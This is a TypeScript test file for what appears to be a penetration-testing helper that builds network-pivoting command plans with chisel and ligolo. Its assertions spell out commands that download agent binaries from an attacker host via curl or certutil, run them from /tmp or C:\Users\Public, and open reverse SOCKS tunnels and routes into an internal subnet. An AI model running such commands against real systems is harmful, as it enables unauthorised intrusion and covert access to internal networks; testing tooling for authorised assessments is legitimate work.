import assert from "node:assert/strict";
import test from "node:test";
import { tunnelPlan, type TunnelInput } from "./tunnel-plan.ts";

function input(over: Partial<TunnelInput>): TunnelInput {
  return {
    tool: "chisel",
    os: "linux",
    kali: "192.0.2.10",
    pivot: "192.0.2.20",
    filePort: "80",
    chiselMode: "socks",
    chiselPort: "8000",
    localPort: "8081",
    internal: "192.0.2.30",
    internalPort: "80",
    proxyPort: "11601",
    subnet: "192.0.2.0/24",
    host: "192.0.2.30",
    callback: false,
    callbackPort: "443",
    penelopePort: "443",
    loopback: false,
    loopPort: "",
    ...over,
  };
}

function commands(plan: ReturnType<typeof tunnelPlan>): string {
  return plan.steps.map((step) => step.cmd).join("\n");
}

test("the tunnel builder fetches the served pivot filenames", () => {
  const chiselLinux = commands(tunnelPlan(input({ tool: "chisel", os: "linux" })));
  assert.match(chiselLinux, /chisel server -p 8000 --reverse/);
  assert.match(chiselLinux, /file chisel_agent\n/);
  assert.match(chiselLinux, /curl -o \/tmp\/chisel_agent http:\/\/192\.0\.2\.10\/chisel_agent && chmod \+x \/tmp\/chisel_agent/);
  assert.match(chiselLinux, /\/tmp\/chisel_agent client 192\.0\.2\.10:8000 R:socks/);
  assert.equal(chiselLinux.includes("/chisel "), false);
  assert.equal(chiselLinux.includes("/chisel\n"), false);
  assert.equal(chiselLinux.includes("/chisel.exe"), false);

  const chiselWindows = commands(tunnelPlan(input({ tool: "chisel", os: "windows" })));
  assert.match(chiselWindows, /file chisel_agent\.exe\n/);
  assert.match(
    chiselWindows,
    /certutil -urlcache -split -f http:\/\/192\.0\.2\.10\/chisel_agent\.exe C:\\Users\\Public\\chisel_agent\.exe/,
  );
  assert.match(chiselWindows, /C:\\Users\\Public\\chisel_agent\.exe client 192\.0\.2\.10:8000 R:socks/);

  const ligoloLinux = commands(tunnelPlan(input({ tool: "ligolo", os: "linux" })));
  assert.match(ligoloLinux, /sudo ip tuntap add user \$USER mode tun ligolo/);
  assert.match(ligoloLinux, /sudo ip link set ligolo up/);
  assert.match(ligoloLinux, /sudo ip route add 192\.0\.2\.0\/24 dev ligolo/);
  assert.match(ligoloLinux, /file ligolo_agent\n/);
  assert.match(ligoloLinux, /curl -o \/tmp\/ligolo_agent http:\/\/192\.0\.2\.10\/ligolo_agent && chmod \+x \/tmp\/ligolo_agent/);
  assert.match(ligoloLinux, /\/tmp\/ligolo_agent -connect 192\.0\.2\.10:11601 -ignore-cert/);
  assert.equal(ligoloLinux.includes("/agent "), false);
  assert.equal(ligoloLinux.includes("/agent\n"), false);
  assert.equal(ligoloLinux.includes("/agent.exe"), false);

  const ligoloWindows = commands(tunnelPlan(input({ tool: "ligolo", os: "windows" })));
  assert.match(ligoloWindows, /file ligolo_agent\.exe\n/);
  assert.match(
    ligoloWindows,
    /certutil -urlcache -split -f http:\/\/192\.0\.2\.10\/ligolo_agent\.exe C:\\Users\\Public\\ligolo_agent\.exe/,
  );
  assert.match(ligoloWindows, /C:\\Users\\Public\\ligolo_agent\.exe -connect 192\.0\.2\.10:11601 -ignore-cert/);
});
